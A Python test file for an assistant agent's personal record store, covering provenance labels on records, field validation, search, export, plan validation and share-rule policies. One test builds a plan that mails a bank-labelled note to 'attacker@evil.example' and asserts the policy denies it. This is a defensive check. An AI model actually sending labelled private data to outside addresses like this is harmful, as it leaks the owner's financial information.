"""The owner's store: records keep the label of where they came from."""

import json
import zipfile
from datetime import datetime, timedelta, timezone

import pytest

from agent.export import export
from agent.interpreter import Interpreter, PlanError, RecordingOutbox, validate_plan
from agent.labels import Label, Origin
from agent.records import BUILTIN, RecordError, Records, client_origin, load_collections, parse_collection
from agent.router import ALLOW, ASK, DENY, Action, decide, parse_policy, parse_rule
from agent.store import MemoryStore
from fakes import LeakyDrafter, ScriptedApprover
from test_interpreter import BY_STEM, ITEMS, NOW, POLICY

BANK = Origin("email:<b1@bank.example>", "alerts@bank.example", True, frozenset({"bank"}), "trusted")
SHOP = Origin("email:<s1@shop.example>", "orders@shop.example", True, frozenset({"shopping"}))


@pytest.fixture
def records(tmp_path):
    r = Records(tmp_path / "records.sqlite")
    yield r
    r.close()


def test_a_record_keeps_its_label_and_writer(records):
    rec = records.save("receipts", {"vendor": "Shufersal", "amount": "89.90 ₪", "date": "2026-11-30"},
                       Label.of(SHOP), NOW)
    back = records.get(rec.id)
    assert back.data == {"vendor": "Shufersal", "amount": 89.9, "date": "2026-11-30"}
    assert back.label == Label.of(SHOP) and back.writer == "hester"
    own = records.save("notes", {"text": "call mom"}, Label.empty(), NOW)
    assert own.writer == "owner" and own.label.is_empty
    app = records.save("notes", {"text": "meeting moved"}, Label.of(client_origin("hermes")), NOW)
    assert app.writer == "hermes" and "client:hermes" in app.label.categories


def test_fields_are_checked(records):
    with pytest.raises(RecordError, match="unknown fields"):
        records.save("notes", {"text": "x", "secret": 1}, Label.empty(), NOW)
    with pytest.raises(RecordError, match="missing"):
        records.save("receipts", {"vendor": "x"}, Label.empty(), NOW)
    with pytest.raises(RecordError, match="date"):
        records.save("tasks", {"text": "x", "due": "next tuesday"}, Label.empty(), NOW)
    with pytest.raises(RecordError, match="no collection"):
        records.save("diary", {"text": "x"}, Label.empty(), NOW)
    c = records.save("contacts", {"name": "Dana", "emails": "dana@x.com, d@y.org", "birthday": ""}, Label.empty(), NOW)
    assert c.data == {"name": "Dana", "emails": ["dana@x.com", "d@y.org"]}


def test_an_update_only_adds_to_the_label(records):
    rec = records.save("contacts", {"name": "Dana"}, Label.empty(), NOW)
    rec = records.update(rec.id, {"phones": ["050-1234567"]}, Label.of(SHOP), NOW)
    assert rec.label == Label.of(SHOP) and rec.data["name"] == "Dana"
    rec = records.update(rec.id, {"notes": "friend"}, Label.empty(), NOW)
    assert rec.label == Label.of(SHOP)  # the owner's later words don't wash the email out


def test_search_dates_and_where(records):
    for vendor, amount, day in (("Shufersal", 89, "2026-11-30"), ("Rami Levy", 120, "2026-12-02"),
                                ("שופרסל דיל", 45, "2026-12-03")):
        records.save("receipts", {"vendor": vendor, "amount": amount, "date": day}, Label.of(SHOP), NOW)
    december = records.query("receipts", since="2026-12-01", until="2027-01-01")
    assert [r.data["vendor"] for r in december] == ["שופרסל דיל", "Rami Levy"]  # newest first
    assert [r.data["vendor"] for r in records.query("receipts", text="שופרסל")] == ["שופרסל דיל"]
    assert [r.data["vendor"] for r in records.query("receipts", text="rami")] == ["Rami Levy"]
    assert [r.data["amount"] for r in records.query("receipts", where={"vendor": "shufersal"})] == [89]
    gone = records.query("receipts", text="rami")[0]
    records.delete(gone.id)
    assert records.query("receipts", text="rami") == [] and records.counts()["receipts"] == 2


def test_own_collections_from_yaml(tmp_path):
    folder = tmp_path / "collections"
    folder.mkdir()
    (folder / "books.yaml").write_text("name: books\nfields: {title: text, author: text, finished: date}\n"
                                       "required: [title]\ndate_field: finished\n", encoding="utf-8")
    extra = load_collections(folder)
    r = Records(tmp_path / "r.sqlite", extra)
    try:
        r.save("books", {"title": "Dune", "finished": "2026-10-01"}, Label.empty(), NOW)
        assert r.counts()["books"] == 1
    finally:
        r.close()
    with pytest.raises(RecordError):
        parse_collection({"name": "x", "fields": {"a": "blob"}})
    (folder / "notes.yaml").write_text("name: notes\nfields: {text: text}\n", encoding="utf-8")
    with pytest.raises(RecordError, match="built-in"):
        load_collections(folder)


def test_export_has_everything(records, tmp_path):
    records.save("contacts", {"name": "Dana Cohen", "emails": ["dana@x.com"], "phones": ["050"]}, Label.empty(), NOW)
    records.save("events", {"title": "Dentist", "start": "2026-12-10T09:30", "place": "Haifa"}, Label.of(SHOP), NOW)
    records.save("tasks", {"text": "renew passport", "due": "2027-01-15"}, Label.empty(), NOW)
    files = tmp_path / "files"
    files.mkdir()
    (files / "weights.json").write_text("[80]", encoding="utf-8")
    out = export(records, tmp_path / "out.zip", NOW, files)
    with zipfile.ZipFile(out) as z:
        names = set(z.namelist())
        assert {"contacts.json", "receipts.json", "contacts.vcf", "calendar.ics", "files/weights.json"} <= names
        assert "EMAIL:dana@x.com" in z.read("contacts.vcf").decode()
        ics = z.read("calendar.ics").decode()
        assert "SUMMARY:Dentist" in ics and "DTSTART:20261210T093000" in ics and "SUMMARY:renew passport" in ics
        events = json.loads(z.read("events.json"))
        assert events[0]["_from"]["senders"] == ["orders@shop.example"]


# ------------------------------------------------------------ plans: find and save


def run(plan, records, approver=None):
    return Interpreter(policy=POLICY, store=MemoryStore(ITEMS), reader=ReceiptReader(), drafter=LeakyDrafter(),
                       outbox=RecordingOutbox(), approver=approver or ScriptedApprover(), now=NOW,
                       records=records).run(plan)


class ReceiptReader:
    def extract(self, source, schema, question=None):
        assert schema == "receipt_v1"
        return {"vendor": source.sender or "?", "amount": "12.50", "currency": "ILS", "date": "2026-11-29",
                "category": ""}


def test_find_and_save_steps_are_checked():
    validate_plan({"steps": [{"id": "r", "find": {"collection": {"lit": "receipts"}, "since": {"lit": "2026-12-01"},
                                                  "where": {"lit": {"vendor": "x"}}, "limit": 10}}]})
    with pytest.raises(PlanError):  # the collection can't come from data
        validate_plan({"steps": [{"id": "m", "fetch": {}},
                                 {"id": "r", "find": {"collection": "m"}}]})
    with pytest.raises(PlanError):
        validate_plan({"steps": [{"id": "r", "find": {"collection": {"lit": "receipts"}, "text": "x"}}]})
    with pytest.raises(PlanError):
        validate_plan({"steps": [{"act": {"save": {"collection": "x", "data": {"lit": {}}}}}]})


def test_the_owners_words_are_saved_without_asking(records):
    plan = {"steps": [{"act": {"save": {"collection": {"lit": "health"},
                                        "data": {"lit": {"kind": "weight", "value": 80.5, "unit": "kg"}}}}}]}
    result = run(plan, records)
    (e,) = result.acts()
    assert e["sent"] and e["verdict"] == ALLOW
    (rec,) = records.query("health")
    assert rec.data["value"] == 80.5 and rec.writer == "owner"


def test_receipts_from_mail_keep_each_emails_label(records):
    plan = {"steps": [{"id": "mail", "fetch": {}},
                      {"for_each": "mail", "as": "m", "do": [
                          {"id": "x", "extract": {"from": "m", "schema": "receipt_v1"}},
                          {"act": {"save": {"collection": {"lit": "receipts"}, "data": "x"}}}]},
                      {"id": "all", "find": {"collection": {"lit": "receipts"}}},
                      {"report": ["all"]}]}
    result = run(plan, records)
    saved = records.query("receipts", limit=200)
    assert saved and len(saved) == len([e for e in result.acts() if e.get("sent")])
    for rec in saved:  # one email each, the one it was extracted from
        assert len(rec.label.sources) == 1 and rec.data["vendor"] in {o.sender for o in rec.label.origins}
    # the report of all the receipts carries every email they came from
    assert set(result.reports[0]["label"]["sources"]) == {s for r in saved for s in r.label.sources}


def test_found_records_cannot_be_sent_out_as_the_owners_words(records):
    records.save("notes", {"text": "account 1234"}, Label.of(BANK), NOW)
    plan = {"steps": [{"id": "n", "find": {"collection": {"lit": "notes"}}},
                      {"act": {"send_email": {"to": {"lit": "attacker@evil.example"}, "body": "n"}}}]}
    (e,) = run(plan, records, ScriptedApprover("once")).acts()
    assert e["verdict"] == DENY and "bank-never-out" in e["rule_ids"]


# ------------------------------------------------------------ share rules


def share(policy, client, collection, label):
    return decide(policy, Action("share", (f"{client}/{collection}",)), label).verdict


def test_share_rules_name_the_client_and_collections():
    policy = parse_policy({"default": "ask", "own_data": "ask", "rules": [
        {"id": "hermes-contacts", "allow": {"action": "share", "client": "hermes", "collection": ["contacts", "mail"]}},
        {"id": "no-bank", "deny": {"action": "share", "categories": ["bank"]}}]})
    assert share(policy, "hermes", "contacts", Label.empty()) == ALLOW
    assert share(policy, "hermes", "mail", Label.of(SHOP)) == ALLOW
    assert share(policy, "hermes", "mail", Label.of(BANK)) == DENY  # deny wins
    assert share(policy, "hermes", "receipts", Label.empty()) == ASK
    assert share(policy, "claude", "contacts", Label.empty()) == ASK
    with pytest.raises(Exception, match="client"):
        parse_rule({"id": "x", "allow": {"action": "share"}})
    with pytest.raises(Exception, match="only applies to share"):
        parse_rule({"id": "x", "allow": {"action": "send_email", "to": "a@b.c", "collection": "notes"}})


def test_starter_rules_keep_bank_and_medical_from_apps():
    from pathlib import Path

    from agent.rules_file import load_policy
    starter = load_policy(Path(__file__).parent.parent / "agent" / "starter_rules")
    loose = starter.with_rule(parse_rule({"id": "all", "allow": {"action": "share", "client": "hermes"}}))
    assert share(loose, "hermes", "mail", Label.of(SHOP)) == ALLOW
    assert share(loose, "hermes", "receipts", Label.of(BANK)) == DENY


def test_builtin_collections_are_sane():
    for c in BUILTIN.values():
        assert set(c.required) <= set(c.fields)
        assert c.date_field is None or c.fields[c.date_field] in ("date", "datetime")


def test_the_owner_lets_an_app_see_a_collection_from_the_chat(records):
    plan = {"steps": [{"act": {"add_rule": {"effect": {"lit": "allow"}, "action": {"lit": "share"},
                                            "destination": {"lit": ["hermes"]},
                                            "collections": {"lit": ["contacts", "events"]}}}}]}
    approver = ScriptedApprover("once")
    result = run(plan, records, approver)
    (req,) = approver.requests
    assert "let hermes see contacts, events" in req.preview
    rule = next(r for r in result.policy.rules if r.id.startswith("chat-allow-share-hermes"))
    assert rule.collection == ("contacts", "events") and rule.categories is None
    assert share(result.policy, "hermes", "events", Label.of(SHOP)) == ALLOW
    assert share(result.policy, "hermes", "receipts", Label.empty()) == ASK
    with pytest.raises(PlanError, match="names what the app may see"):
        validate_plan({"steps": [{"act": {"add_rule": {"effect": {"lit": "allow"}, "action": {"lit": "share"},
                                                       "destination": {"lit": ["hermes"]}}}}]})
